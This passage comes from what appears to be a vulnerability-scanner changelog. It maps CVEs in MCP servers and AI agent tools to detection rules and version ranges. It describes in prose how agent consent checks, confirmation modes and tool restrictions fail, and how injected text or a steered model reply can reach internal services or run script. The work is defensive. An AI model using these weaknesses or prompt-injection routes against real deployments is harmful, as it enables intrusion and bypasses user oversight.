Read in the tarballs: 2.2.4 has no such tool, 2.2.5 and 2.3.6 return early, 2.3.7 (9faa3bea)
refuses a path that resolves to no allowed project. 2.3.7-next.135 to next.138 lack the fix and
read as 2.3.7, so they go unreported, and the rule says so. Its own rule beside the catalog
one: the fixes differ, and every release in this range is reported by both. The record names
the GitHub project alone, so no feed entry is made.

### CVE-2026-137931 and CVE-2026-137932 (not filed): new pin 2026-12-02

**Language Servers for AWS gets `AAK-MCP-AWSLSP-CVE-2026-137931-001`: npm
`@aws/lsp-codewhisperer` from 0.0.113 below 0.0.127, HIGH.** The language server behind the
Amazon Q Developer IDE plugins starts the MCP servers a workspace's `.amazonq/` configs declare.
0.0.113 (Language Servers 1.65.0) added a consent store keyed by server name, config fingerprint
and workspace hash. Up to 0.0.119 one of the last two was enough, so an edited or copied config
kept an earlier approval (CVE-2026-137932, fixed in 0.0.120); up to 0.0.126 the fingerprint
hashed `env` alone, not the `__additionalEnv__` merged into the spawn environment or the headers
(CVE-2026-137931, fixed in 0.0.127). Amazon's records give both ranges in Language Servers and
npm numbers. Read in the tarballs: 0.0.112 has no consent store, 0.0.113 and 0.0.119 match with
`||`, 0.0.120 and 0.0.126 with `&&` over the narrow fingerprint, and 0.0.127 hashes the merged
environment and headers and drops the old approvals.

One rule: both records are HIGH, and 0.0.113 below 0.0.120 sits inside 0.0.113 below 0.0.127,
as the codebase-memory-mcp rule carries CVE-2026-114497 inside its range. Below 0.0.113 there is
no consent check at all; that is CVE-2026-12957 (Language Servers below 1.65.0), which this
ledger has not dispositioned, and the rule leaves it out and says so. `latest` was 0.0.135, so a
version must be stated. The IDE plugins fetch the server themselves and state no version in a
project, so only a project that declares the npm package is read. Neither record maps to a
package for the feed.

### CVE-2026-137188 (not filed): new pin 2026-12-02

**PinePaper's MCP server gets `AAK-MCP-PINEPAPER-CVE-2026-137188-001`: npm
`@pinepaper.studio/mcp-server` from 1.6.13 below 1.6.22, MEDIUM.** The import tools, then media
and audio beats from 1.6.14 and the brand kit's `from_url` from 1.6.18, fetched a URL the caller
chose, SVG-embedded URLs included, with redirects followed and no address check, so injected
text could read loopback, private, link-local and NAT64 local-use services back into the
conversation. GHSA-r32g-3hfv-h4jj gives 1.6.13 to 1.6.21, patched in 1.6.22. Read in the
tarballs: 1.6.12 fetches no tool URL on the server, 1.6.13 and 1.6.21 call
`fetch(url, { redirect: 'follow' })`, and 1.6.22 sends every such fetch through `safeFetch`,
which refuses local addresses, pins the one it resolved and checks each hop. `latest` was 1.7.1,
so a version must be stated. Not on PyPI.

### CVE-2026-102735 (not filed): on the 4.1.10 rule 2026-12-02

**mcp-server-kubernetes's SSE transport joins `AAK-MCP-K8S-CVE-2026-134817-001` with no change
to its bounds: 0.4.0 below 4.0.8, HIGH.** The SSE transport, started only with
`ENABLE_UNSAFE_SSE_TRANSPORT` set, checked no Host header, so a DNS rebinding page reached the
server's tools. The record says below 4.0.8 with no lower bound; GHSA-9j3p-gvw3-h8r8 says from
0.4.0. Read in the tarballs: 0.3.0 has no SSE transport, 0.4.0 adds it, 4.0.7 checks no Host on
it, and 4.0.8 accepts only the loopback names and the configured `HOST` unless
`DNS_REBINDING_PROTECTION=false`. That range sits inside the row's 0.3.0 below 4.1.10, in the
same HIGH band, so the record joins the npm row and the `flux159/mcp-server-kubernetes` image row
and neither floor moves; 0.3.0 and 4.0.8 to 4.1.9 carry CVE-2026-134817 alone. The record names
the GitHub project alone, so no feed entry is made.

### CVE-2026-128115 (not filed): out of scope 2026-12-02

**claw-code: out of scope, no rule and no row.** claw-code (ultraworkers/claw-code) is a Rust
coding agent whose `ConfigLoader` strips `hooks` from a repository's `.claw.json` and
`.claw/settings.json` but keeps their `mcpServers`, and startup tool discovery spawns each stdio
server, so a cloned repository runs a program as the user who starts `claw` in it. Fluid
Attacks' record names the product alone and lists 0.1.11 through 0.1.16; its advisory traced
the path at v0.1.11 and v0.1.16. Read at the tags: `strip_untrusted_project_hooks` and the
unfiltered `merge_mcp_servers` are the same at v0.1.3, the first tag, and `config.rs` and
`main.rs` are identical at v0.1.10 and v0.1.11, so the record's lower bound is where it was
checked, not where the code starts. v0.1.16 (0492eb3a) is main's head and the newest release on
2026-12-02, so there is no fix.

Nothing a project declares or launches names it. The Rust workspace is `publish = false`, and
crates.io's `claw-code` is avala-ai's renamed `agent-code`, which the README warns about.
Releases ship binaries (`claw-linux-x64`, `claw-macos-arm64`, `claw-windows-*.exe`), and the
`Containerfile` builds a local development image; Docker Hub has none and GHCR serves no public
one under `ultraworkers/claw-code`. npm has no
`claw-code`, and PyPI's `claw-code` (0.2.0 to 0.2.3, April 2026) is a Python Ollama REPL on its
own version line with no MCP loader, so no release of it reaches 0.1.11. A published package,
an image tagged by release, or a fixed release that a launch row could match would reopen it.

### CVE-2026-136657 (not filed): new pin 2026-12-02

**IBM ContextForge gets `AAK-MCP-CONTEXTFORGE-CVE-2026-136657-001`: PyPI
`mcp-contextforge-gateway` from 1.0.0 below 1.1.2, and the image
`ghcr.io/ibm/mcp-context-forge` at the same tags, MEDIUM.** LLM Chat lets a signed-in user
connect to an MCP server by URL. `/llmchat/connect` checked the URL once with
`SecurityValidator.validate_url`, which resolves the name, and the transport then connected by
hostname and resolved it again, so a name that answers with a public address and then an
internal one reached MCP servers on the gateway's networks. IBM's bulletin 7298679 names
v1.0.0 to v1.1.1 and gives v1.1.2 as the fix; the record states no fix. Read in the wheels:
0.9.0 and 1.0.0rc1 ship LLM Chat with no URL check at all (the check arrives in the
v1.0.0-RC2 tag), 1.0.0 and 1.1.1 check once and connect by name, and 1.1.2 (a1c3293b,
IBM/mcp-context-forge PR 7658) validates on every connection and dials only the checked
addresses.

1.1.2 is above every ContextForge floor (1.0.9, 1.1.0 and 1.1.1), so this is its own rule, and
1.1.1 fires it alone. The 1.0.0 betas and release candidates read as 1.0.0 and are reported;
0.9.0 stays with `AAK-MCP-CONTEXTFORGE-CVE-2026-77822-001`. `latest` was 1.1.2 on PyPI and the
v1.1.2 digest on GHCR, so a version or tag must be stated. IBM's workaround,
`LLMCHAT_ENABLED=false`, is not read. Two older tests that counted the ContextForge rules on
1.0.5 and 1.0.11 now count this one too.

### CVE-2026-137930 (not filed): new pin 2026-12-02

**Strands Agents Tools gets `AAK-STRANDSTOOLS-CVE-2026-137930-001`: PyPI `strands-agents-tools`
from 0.1.0 below 0.8.8, MEDIUM.** `http_request` sends an `api_key` credential as `X-API-Key`
and follows redirects through a plain `requests.Session`, which drops only `Authorization` when
a redirect changes host, so a key `HTTP_REQUEST_TOKEN_CONFIG` binds to one host reaches the host
that host redirects to. AWS's record and GHSA-7856-jqx5-q7fv give every release below 0.8.8.
Read in the wheels: 0.0.1 is a placeholder with no tools; 0.1.0 ships `http_request` with the
header and redirects on; `HTTP_REQUEST_TOKEN_CONFIG` arrives in 0.3.0 (0.2.23 reads any
variable the model names, for any host); 0.8.7 still builds a plain session; 0.8.8 adds
`_SafeRedirectSession`, which keeps only a short list of safe headers on a cross-host redirect.

The package is deprecated: `http_request` warns from 0.8.9, and importing it raises ImportError
from 0.9.0, `latest` on 2026-12-02, so a version must be stated. The vendor's remedy is the
SDK's own `http_request`. Releases below 0.3.0 are reported for the same redirect, though they
have no allowlist to get around. npm's `strands-agents-tools` is another author's 0.0.1
placeholder. Not an MCP surface.

### CVE-2026-137184 (not filed): new pin 2026-12-02

**PowerShell MCP gets `AAK-MCP-POWERSHELL-CVE-2026-137184-001`: npm `@imrrd/powershell-mcp`
below 0.5.3 and the unscoped `powershell-mcp` below 0.3.2, HIGH.** `winrm_exec`, given explicit
credentials, built a PowerShell script holding the WinRM user name and plaintext password and
passed it as the child's `-Command` argument, so anything that reads process command lines on
the MCP host recovers the credential. The record says below 0.5.3; GHSA-mf4q-589h-8gwx names
`@imrrd/powershell-mcp` up to 0.5.2, fixed in 0.5.3, and the unscoped package up to 0.3.2 with
no patched release.

Read in the npm tarballs: unscoped 0.3.0 and 0.3.1, and scoped 0.3.2 (the first of each), 0.4.2
and 0.5.2 build the script with the password in it; scoped 0.5.3 keeps a fixed bootstrap in
argv and sends the credentials over stdin. Unscoped 0.3.2, marked deprecated, holds no server
code: its bin imports `@imrrd/powershell-mcp`, which it requires at ^0.5.2, so a fresh install
runs 0.5.3. The unscoped row therefore stops below 0.3.2, against the advisory, and a lockfile
that pins scoped 0.5.2 under it is reported on that entry. `latest` was 0.9.1 scoped and 0.3.2
unscoped, so a version must be stated. PyPI's `powershell-mcp` (1.0.x) is datamaster's, another
project.

### CVE-2026-137186 (not filed): new image pin 2026-12-02

**Plugged.in gets `AAK-MCP-PLUGGEDIN-CVE-2026-137186-001`: the image `veriteknik/pluggedin`
below 4.0.0, every tag Docker Hub has, HIGH.** Plugged.in is a self-hosted web app that manages
MCP servers. When a signed-in user adds a STDIO server, `PackageManager.transformCommand()` takes
a package name from its arguments, `validateCommandArgs` lets shell metacharacters through, and
the pnpm and uv handlers run `pnpm add` and `uv pip install` with that name through `exec`, a
shell, before the bubblewrap or firejail sandbox applies. GitHub's record and
GHSA-m623-vm42-63fg give below 4.0.0 (CVSS 4.0 8.7; the advisory itself says critical). Read at
the tags: `lib/mcp/package-manager` is absent at v2.3.0 and ships in v2.7.0 with `exec`; v3.3.0
still interpolates the name; v4.0.0 carries the fix (ebadd474, PR 204), `execFile` with an
argument vector and a name check.

npm has no `pluggedin-app`: the repository's package.json is private. Docker Hub's
`veriteknik/pluggedin`, which docker-compose.production.yml on main still pulls as `latest`,
holds v2.10.3 to 2.20.0 and a 1.12.0 whose label names 3a2fc280, a commit at version 2.19.0;
`latest` was that 1.12.0 digest on 2026-12-02, and nothing from 3.0.0 on was pushed there. So
every tag there is affected, `latest` and untagged included, and the row has no lower bound.
The fixed releases ship only as `ghcr.io/veriteknik/pluggedin-app` (v4.0.0, v4.1.0 and a
`latest` built from main on 2026-10-06), which the rule does not read, and the repository's own
docker-compose.yml builds a local image. The flaw is the app's own MCP-management code, so the
image is pinned, as Dagu's and APISIX's were.

### CVE-2026-138389 (not filed): new image pin 2026-12-02

**Agent Zero gets `AAK-AGENTZERO-CVE-2026-138389-001`: the image `agent0ai/agent-zero`, every
release tag through v2.16, with no fixed release, HIGH.** Agent Zero asks for a login only while
`usr/.env` holds `AUTH_LOGIN`: `get_credentials_hash()` returns None without it, and
`requires_auth` and the WebSocket check then let every request through. Saving settings
rewrites the file in place (`open(..., "r+")`, then `truncate()`), so a crash or a full disk
during a save leaves the next start with no authentication and no warning (agent0ai/agent-zero
issue 2019, open). VulDB's record names Agent Zero by CPE and lists 2.0 to 2.16, and the fix it
cites, PR 2079, was open on 2026-12-02. Read at the tags: v0.9.1.2, the oldest image, checks
HTTP Basic credentials only when `AUTH_LOGIN` and `AUTH_PASSWORD` are set; v0.9.7 and v1.1 pass
a request when the hash is missing; v2.16, main, `ready` and the `v3` branch are unchanged. So
the row has no lower bound, and the record's range is narrower than the code's.

Agent Zero ships as `agent0ai/agent-zero` on Docker Hub, which the README and compose file run
(`latest`, the v2.16 digest on 2026-12-02), tagged by release from v0.9.1.2, two-part (`v2.16`)
from v1.1. With no fix, the floor is the next release, v2.17, as MetaMCP's is the next patch, so
`latest` and an untagged reference are reported until a fixed image takes `latest`. `v3`,
`ready`, `testing` and `development` are branch builds and are not read. A launch row for
`AAK-KNOWN-VULN-002`, which AgentDock got, would carry nothing here: the record lists two-part
releases, which the feed's version order does not read, so `aak update` maps it and builds no
entry, which the tests measure. PyPI's `agent-zero` (an outbound voice agent framework) and npm's
(Rosefalk/agent-zero) are other projects, and `frdel/agent-zero-run`, the image's earlier name,
stops at v0.9.1.1. Not an MCP surface.

### CVE-2026-139889 (not filed): new pin 2026-12-02

**Kimi Code gets `AAK-KIMICODE-CVE-2026-139889-001`: npm `@moonshot-ai/kimi-code` from 0.29.0,
every release, MEDIUM.** A global `[tools]` section in config.toml turns tools off for every
session. `AgentToolPolicyService` reads it with `config.get`, and the config service keeps
running when config.toml cannot be read, so a truncated, unreadable or replaced file installs no
restriction and a disabled `Bash` or `FetchURL` is offered and runs again. VulDB's record names
Kimi Code by CPE and lists 2.5.0 to 2.5.2; the PR it cites, MoonshotAI/kimi-code PR 4761
(`assertValid` before the policy is cached), was open on 2026-12-02.

Read in the npm tarballs, whose CLI is bundled in `dist/main.mjs`: 0.28.1 has no `[tools]`
section; 0.29.0 adds it, read this way over a config load that falls back to an empty file;
2.0.0, 2.4.1, 2.5.2, 2.5.3, 2.8.1 (`latest`) and that day's 2.9.0 canary still read it this
way, and so does the source on main. So the row starts at 0.29.0 and has no floor, and an unversioned
reference is reported. Releases from 0.29.0 below 0.31.1 also fire
`AAK-MCP-KIMICODE-CVE-2026-95660-001`, for the trust prompt. The README installs a binary
through a script, which states no version AAK reads. PyPI's `kimi-code` and `kimi-cli` are the
Python CLI and npm's unscoped `kimi-code` another project. Not an MCP surface.

### CVE-2026-114496, CVE-2026-114497 and CVE-2026-114499 (not filed): read again 2026-12-02

**codebase-memory-mcp: no change, and no second ledger row.** The order asked for these three as
below 0.10.0. NVD's records, read again on 2026-12-02, are the ones saved on 2026-11-26 field for
field, and each keeps its own fix: CVE-2026-114496 (`detect_changes`) is below 0.9.0, on
`AAK-MCP-CODEBASEMEMORY-CVE-2026-114494-001` (floor 0.9.0); CVE-2026-114497 (the Windows
process-kill route) is below 0.9.1-rc.1 and CVE-2026-114499 (the .gitignore matcher) below
0.10.0, both on `AAK-MCP-CODEBASEMEMORY-CVE-2026-114499-001` (floor 0.10.0, which PyPI needs for
CVE-2026-114497). Only CVE-2026-114499's record says 0.10.0. Their rows stay in the 2026-11-26
section; a second row would re-date them on the latency page, and the tests check each keeps one.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-137189 | 9.3 (4.0) | `jupyter-mcp-server` (PyPI, image `datalayer/jupyter-mcp-server`) | **New pin** `AAK-MCP-JUPYTER-CVE-2026-137189-001` (CRITICAL): below 2.1.3, read in the wheels, with no lower bound as the record gives none; the image's tags below 2.1.3 too. A stated version or tag required. `AAK-MCP-JUPYTER-CVE-2026-77318-001` stays; 0.5.0 to 1.0.2 fire both. | not filed |
| CVE-2026-40217 | 8.8 | `litellm` (PyPI) | **New pin** `AAK-MCP-LITELLM-CVE-2026-40217-001` (HIGH, CISA KEV 2026-11-18): 1.81.8 up to 1.83.9, the GHSA and PYSEC range (1.81.7 has no endpoint, read in the wheels); fixed in 1.83.10. 1.83.9 already ships the RestrictedPython sandbox, and Snyk lists below 1.83.9. A stated version required. | not filed |
| CVE-2026-140348 | 9.1 | `aiui` (PyPI) | **New pin** `AAK-MCP-AIUI-CVE-2026-140348-001` (CRITICAL): 0.3.56 up to 0.3.154, where `AUTH_ENFORCE` and the `/api/`-only middleware ship; the record's packageURL brings earlier releases to `AAK-KNOWN-VULN-001` after `aak update`. A stated version required. Not an MCP surface. | not filed |
| CVE-2026-141591 | 8.6 | `mcp-fetch-server` (npm) | **New pin** `AAK-MCP-FETCHSERVER-CVE-2026-141591-001` (HIGH): every release below 1.2.0, read in the tarballs (the record gives 1.1.0 to 1.1.2; 1.0.x is CVE-2025-65513 and GHSA-fpff-ph4c-32c8); a stated version required. | not filed |
| CVE-2025-65513 | 7.5 | `mcp-fetch-server` (npm) | The same pin as CVE-2026-141591, `AAK-MCP-FETCHSERVER-CVE-2026-141591-001`: 1.0.0 to 1.0.2, fixed in 1.1.0, below its floor. Never ledgered before. | not filed |
| CVE-2026-140133 | 7.3 | `mcp-use` (PyPI) | **New pin** `AAK-MCP-MCPUSE-CVE-2026-140133-001` (HIGH): every release from 1.4.1, read in the wheels (the record lists 1.7.0 and 1.7.1); no fixed release, so an unversioned reference is reported. | not filed |
| CVE-2026-140425 | 7.0 | `hermes-agent` (PyPI) | **New pin** `AAK-HERMES-CVE-2026-140425-001` (HIGH): below 0.22.7, every PyPI release (0.13.0 to 0.19.0), read in the wheels (the record starts at 0.16.0); PyPI has no fixed release, so an unversioned reference is reported. Not an MCP surface. | not filed |
| CVE-2026-53869 | 7.5 | `hermes-agent` (PyPI) | The same pin as CVE-2026-140425, `AAK-HERMES-CVE-2026-140425-001`: below 0.15.0 by the wheels (the record says below 0.16.0), inside its range. Never ledgered before. | not filed |
| CVE-2026-140426 | 4.3 | `@zereight/mcp-gitlab` (npm) | **New pin** `AAK-MCP-GITLAB-ZEREIGHT-CVE-2026-140426-001` (MEDIUM): 2.1.26 up to 2.3.31, read in the tarballs; fixed in 3.0.0 (1165ed71). 2.3.32-next.268 to next.271 carry the fix and read as 2.3.32, so they are reported. A stated version required. | not filed |
| CVE-2026-137187 | 5.4 | `@zereight/mcp-gitlab` (npm) | **New pin** `AAK-MCP-GITLAB-ZEREIGHT-CVE-2026-137187-001` (MEDIUM): 2.2.5 up to 2.3.6, read in the tarballs; fixed in 2.3.7 (9faa3bea). 2.3.7-next.135 to next.138 lack the fix and read as 2.3.7, so they are not reported. A stated version required. | not filed |
| CVE-2026-137931 | 7.8 | `@aws/lsp-codewhisperer` (npm) | **New pin** `AAK-MCP-AWSLSP-CVE-2026-137931-001` (HIGH): 0.0.113 up to 0.0.126, read in the tarballs; fixed in 0.0.127 (Language Servers 1.78.0). A stated version required. | not filed |
| CVE-2026-137932 | 7.8 | `@aws/lsp-codewhisperer` (npm) | The same pin as CVE-2026-137931, `AAK-MCP-AWSLSP-CVE-2026-137931-001`: 0.0.113 up to 0.0.119, fixed in 0.0.120 (Language Servers 1.71.0), inside that rule's range. | not filed |
| CVE-2026-137188 | 6.1 | `@pinepaper.studio/mcp-server` (npm) | **New pin** `AAK-MCP-PINEPAPER-CVE-2026-137188-001` (MEDIUM): 1.6.13 up to 1.6.21, read in the tarballs; fixed in 1.6.22. A stated version required. | not filed |
| CVE-2026-102735 | 7.5 | `mcp-server-kubernetes` (npm, image `flux159/mcp-server-kubernetes`) | The same pin as CVE-2026-134817, `AAK-MCP-K8S-CVE-2026-134817-001` (HIGH): the SSE transport from 0.4.0 below 4.0.8, read in the tarballs, inside that rule's 0.3.0 below 4.1.10; no bound moves. | not filed |
| CVE-2026-128115 | 8.4 (4.0) | claw-code (ultraworkers/claw-code, release binaries only) | **Out of scope**: the record names the product alone, the Rust workspace is not published, crates.io's and PyPI's `claw-code` are other projects, no image is public, and v0.1.16, the newest release, is affected. A package, an image or a fixed release would reopen it. | not filed |
| CVE-2026-136657 | 4.9 | `mcp-contextforge-gateway` (PyPI, image `ghcr.io/ibm/mcp-context-forge`) | **New pin** `AAK-MCP-CONTEXTFORGE-CVE-2026-136657-001` (MEDIUM): 1.0.0 up to 1.1.1, the package and the image tags, read in the wheels (IBM's bulletin gives 1.1.2 as the fix); a stated version or tag required. | not filed |
| CVE-2026-137930 | 6.5 | `strands-agents-tools` (PyPI) | **New pin** `AAK-STRANDSTOOLS-CVE-2026-137930-001` (MEDIUM): 0.1.0 up to 0.8.7, read in the wheels; a stated version required. The package is deprecated from 0.9.0. Not an MCP surface. | not filed |
| CVE-2026-137184 | 7.8 | `@imrrd/powershell-mcp`, unscoped `powershell-mcp` (npm) | **New pin** `AAK-MCP-POWERSHELL-CVE-2026-137184-001` (HIGH): scoped below 0.5.3, unscoped 0.3.0 and 0.3.1 (its 0.3.2 runs the scoped package), read in the tarballs; a stated version required. | not filed |
| CVE-2026-137186 | 8.7 (4.0) | Plugged.in (image `veriteknik/pluggedin`) | **New image pin** `AAK-MCP-PLUGGEDIN-CVE-2026-137186-001` (HIGH): every Docker Hub tag (v2.10.3 to 2.20.0, a 1.12.0 built from 2.19.0 code, and `latest`), below 4.0.0, read at the tags; the fixed releases ship only as `ghcr.io/veriteknik/pluggedin-app`. npm has no `pluggedin-app`. | not filed |
| CVE-2026-138389 | 7.3 | Agent Zero (image `agent0ai/agent-zero`) | **New image pin** `AAK-AGENTZERO-CVE-2026-138389-001` (HIGH): every release tag through v2.16 and `latest`, read at the tags (the CNA lists 2.0 to 2.16); no fixed release (PR 2079 is unmerged), so the floor is the next release, v2.17. Not an MCP surface. | not filed |
| CVE-2026-139889 | 5.3 | `@moonshot-ai/kimi-code` (npm) | **New pin** `AAK-KIMICODE-CVE-2026-139889-001` (MEDIUM): every release from 0.29.0, read in the tarballs (the CNA lists 2.5.0 to 2.5.2); the fix, PR 4761, is unmerged, so no floor and an unversioned reference is reported. Not an MCP surface. | not filed |

## 2026-11-30 (v0.6.37): OpenHands agent server, cc-connect, AgentDock and OpenAgents, 2 new rules

Four records published on 29 Nov, read against NVD's API record and the CVE record as saved on
2026-11-30 (tests/fixtures/nvd_cna), and against the wheels, the npm tarballs, the release tags
and the image tags. The watcher filed none. OpenHands' agent server gets a PyPI pin with no
floor, since its fix is unmerged, and cc-connect an npm pin whose fix is a pre-release. The
second AgentDock record reaches the launch row #1300 wrote for CVE-2026-138077, unchanged, and
both are measured on it. OpenAgents names a commit and nothing a project can declare or
launch. Each claim is measured on a firing fixture and a negative one, in
tests/test_cve_batch_2026_11_30.py.

### CVE-2026-138167 (not filed): new pin 2026-11-30

**The OpenHands agent server gets `AAK-OPENHANDS-CVE-2026-138167-001`: PyPI
`openhands-agent-server` from 1.20.1, every release, MEDIUM.** `FileSettingsStore.load` returns
None for a `settings.json` it cannot parse, validate or decrypt with the current
`OH_SECRET_KEY`, the same answer it gives for a missing file, and the settings reads then use
`PersistedSettings()`, whose `confirmation_mode` is off. A conversation the operator set to ask
for approval then runs risky actions unasked. VulDB's record names software-agent-sdk by CPE
and lists 1.64.0 and 1.64.1; the issue it cites, #6370, confirmed it on v1.59.0, and the PR it
cites, #6435 (`load_existing`), was still open on 2026-11-30.

Read in the wheels: the store and the settings API ship in `openhands-agent-server` alone, and
the `openhands-sdk`, `openhands-tools` and `openhands-workspace` wheels hold no copy. 1.20.0 has
no persisted settings. 1.20.1 adds `persistence/store.py`, returning None on a decode or
validation error, and `GET /api/settings` returning `store.load() or PersistedSettings()`; the
SDK's `ConversationSettings` at v1.20.1 defaults `confirmation_mode` to off and gives
`NeverConfirm` for it. 1.64.0, 1.64.1 and 1.65.0, the newest on PyPI, still fall back, now
also in the OpenAI-compatible gateway and the profile routes. So the row starts at 1.20.1 and
has no floor, and an unversioned reference is reported. The images
`ghcr.io/openhands/agent-server:<release>-python` exist for 1.64.0, 1.64.1 and 1.65.0 and are
not read.
`AAK-AGENT-SERVER-NOAUTH-001`, CVE-2026-112346's rule on the same SDK, keeps its 1.52.0 fix.
Not on npm, not an MCP surface.

### CVE-2026-138443 (not filed): launch row 2026-11-30

**AgentDock's `/context` reaches the reviewed launch row for `ghcr.io/uvwt/agentdock` and
`agentdockio/agentdock`, every tag through v1.2.0, through `AAK-KNOWN-VULN-002`; no rule.**
`GET /context` serves AgentDock's capability index (filesystem paths, plugin and MCP
inventory, memory metadata) behind the token gate alone, so with no token, the default, a DNS
rebinding page or an exposed tunnel reads it, while the runtime API refuses the same request
since 69cc02fa. VulnCheck's record gives `pkg:golang/github.com/uvwt/agentdock` from 0 up to
1.2.0 inclusive, and the issue it cites, #271, was open on 2026-11-30. Read at the tags:
`internal/httpx/server.go` registers `/context` from v0.2.0 (not v0.1.0), and its handler at
v1.2.0, which is main's head (767b09df), asks for the token alone; #271 read it with a
foreign Host header. GHCR has images from v0.4.0 and Docker Hub from
v0.5.0, both up to v1.2.0, whose digest `latest` is on both; nothing newer was tagged.

The record carries a packageURL and no `repo`, so `nvd_feed.map_launch` reaches the AgentDock
row #1300 added by vendor and product, `uvwt` and `agentdock`, with no change to the row. After
`aak update` it reports a tag up to v1.2.0 at MEDIUM (the feed's lowest level; the CVSS 3.1
score is 3.1), and v1.2.1 or later not at all. The same packageURL maps the Go module, so a
`go.mod` that requires `github.com/uvwt/agentdock` v1.2.0 or earlier gets
`AAK-KNOWN-VULN-001`. CVE-2026-138077, the runtime API record of 2026-11-29, lands on the
same row and keeps its one ledger row there: v1.1.0 and v1.1.1 at HIGH, measured again here
beside this record, so those two tags get one finding for each.

### CVE-2026-138328 (not filed): new pin 2026-11-30

**cc-connect gets `AAK-CCCONNECT-CVE-2026-138328-001`: npm `cc-connect` from 1.5.0 below
1.5.2, MEDIUM.** cc-connect bridges local coding agents to chat platforms, and its WPS
Agentspace adapter, unlike the other adapters, took no `allow_from` list: `handleUserMessage`
passed every message to the agent, so any WPS user who could message the bound app drove the
operator's agent. VulDB's record names cc-connect by CPE and lists 1.5.1-beta.0 to 1.5.1-beta.3
affected and 1.5.1-beta.4 unaffected. The code read puts the adapter earlier: it is absent at
v1.5.0-beta.2 and ships in v1.5.0-beta.3, and v1.5.0 to v1.5.1-beta.3 call no
`core.AllowList`. The fix is 1.5.1-beta.4 (57c2dacd, PR #1962, merged as 3c315830), and
1.5.2 to 1.5.4 carry it. From the fix an empty `allow_from` still lets every chat through,
with a warning.

npm's `cc-connect` is the project's: its postinstall downloads the GitHub release binary of
its own version, the same `install.js` in 1.5.0-beta.3, 1.5.1-beta.3 and 1.5.1-beta.4. npm has
1.5.1-beta.1, beta.3 and beta.4; no release is named 1.5.1-beta.0 or 1.5.1. The pin table reads
a pre-release as its release, so the floor is 1.5.2 and the start 1.5.0: 1.5.0-beta.1 and
beta.2, which have no adapter, and 1.5.1-beta.4, the fix, are reported too, and the rule says
so. `latest` was 1.5.4, so a version must be stated. Not on PyPI, and no image.

### CVE-2026-138332 (not filed): out of scope 2026-11-30

**xlang-ai OpenAgents: out of scope, no rule and no row.** The Data Agent's
`run_program_local` runs model-written Python in the server's own IPython shell. VulDB's record
names OpenAgents by CPE and lists one commit, ff2e4644, as affected; that is main's head, a
README change of 2024-11-18, and the fix is PR #167, open since 2026-10-27. The repository has
no release and no tag, and its compose file builds `openagents-backend` and
`openagents-frontend` locally. Docker Hub's `xlanglab` holds only the code interpreter image,
PyPI's `openagents` is openagents-org's framework and npm's `real-agents` another project. So
nothing a project declares or launches names a release of it. A release, a published package
or an image of the backend would reopen it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-138167 | 5.3 | `openhands-agent-server` (PyPI) | **New pin** `AAK-OPENHANDS-CVE-2026-138167-001` (MEDIUM): every release from 1.20.1, read in the wheels (NVD lists 1.64.0 and 1.64.1); the fix, PR #6435, is unmerged, so no floor and an unversioned reference is reported. Not an MCP surface. | not filed |
| CVE-2026-138443 | 3.1 | AgentDock (images `ghcr.io/uvwt/agentdock`, `agentdockio/agentdock`; Go module) | **Launch row** for `AAK-KNOWN-VULN-002`, #1300's AgentDock row reached by vendor and product: every tag through v1.2.0, at MEDIUM, no fixed release. The Go module through `AAK-KNOWN-VULN-001`. No rule. | not filed |
| CVE-2026-138328 | 6.3 | `cc-connect` (npm) | **New pin** `AAK-CCCONNECT-CVE-2026-138328-001` (MEDIUM): 1.5.0-beta.3 up to 1.5.1-beta.3, read at the tags (NVD lists 1.5.1-beta.0 to beta.3); fixed in 1.5.1-beta.4 (57c2dacd, PR #1962). Pre-releases read as their release, so 1.5.0-beta.1, beta.2 and 1.5.1-beta.4 are reported too; 1.5.2 clears it. A stated version required. | not filed |
| CVE-2026-138332 | 7.3 | xlang-ai OpenAgents (GitHub only) | **Out of scope**: the record names a commit, and the project publishes no release, tag, package or image; a published artifact would reopen it. | not filed |

## 2026-11-29 (v0.6.37): Pydantic AI Harness, SiYuan, Pydantic Deep, DB-GPT and AgentDock, 4 new rules

Six records published from 26 to 28 Nov, read against NVD's API record and the CVE record as
saved on 2026-11-29 (tests/fixtures/nvd_cna), and against the wheels, the release tags and the
image tags. The watcher filed one, CVE-2026-136638, as #1293. Three are PyPI pins and one an
image pin. DB-GPT and AgentDock are named by CPE alone, so each gets a reviewed launch row for
`AAK-KNOWN-VULN-002`, and DB-GPT's PyPI package a pin as well; bigcommerce-api-mcp, asked about
again, still gets no row. Each claim is measured on a firing fixture and a negative one, in
tests/test_cve_batch_2026_11_29.py.

### CVE-2026-136638 (#1293): new pin 2026-11-29

**Pydantic AI Harness gets `AAK-PYDANTICAI-HARNESS-CVE-2026-136638-001`: PyPI
`pydantic-ai-harness` from 0.24.0 below 0.74.0, MEDIUM.** `PlaywrightBrowser` enforces its egress
policy in a route guard that took any URL with a backslash for hostless, and the guard lets
hostless script and asset requests through, so a page's script reached private addresses, hosts
outside `allowed_domains` and hosts in `blocked_domains` by putting a backslash in a query string.
The record (Pydantic's CNA) and GHSA-g87v-g79r-whvj give 0.24.0 through 0.73.0, fixed in 0.74.0.
Read in the wheels: 0.23.0 has no `playwright` capability, 0.24.0 and 0.73.0 return no host from
`_url_host` for any URL holding a backslash, and 0.74.0 moves the check to
`_browser_egress.url_host`, which looks only before the query and fragment. `latest` was 0.77.0,
so a version must be stated. Not on npm, and not an MCP surface, like the harness's other rule.

The watcher filed it as "pin floor stale" against `AAK-PYDANTICAI-HARNESS-CVE-2026-133161-001`
(0.4.0 below 0.70.0, HIGH, the quadratic `strip_ansi`). The ranges overlap, but the flaw, the fix
and the band differ, so the record gets its own rule and that rule's floor stays at 0.70.0;
0.24.0 to 0.69.0 fire both. The CNA record names the package by collectionURL, so
`AAK-KNOWN-VULN-001` also reports it after `aak update`, and stands down where this rule reports
the same line.

### CVE-2026-137469 (not filed): new image pin 2026-11-29

**SiYuan gets `AAK-SIYUAN-CVE-2026-137469-001`: the image `b3log/siyuan` from v3.7.0 below
v3.8.11, HIGH.** The AI agent chat panel rendered the final reply, and the saved replies a
session reloads, into `innerHTML` with a Lute engine whose sanitiser was off, so event handlers in
a model's reply survived. Whoever steers the reply, through text the agent reads or a configured
model endpoint, runs script in the window, and in the desktop app in local-kernel mode OS
commands. GHSA-3rvg-qxwg-f3c6 gives 3.7.0 through 3.8.10, patched in v3.8.11. Checked in the
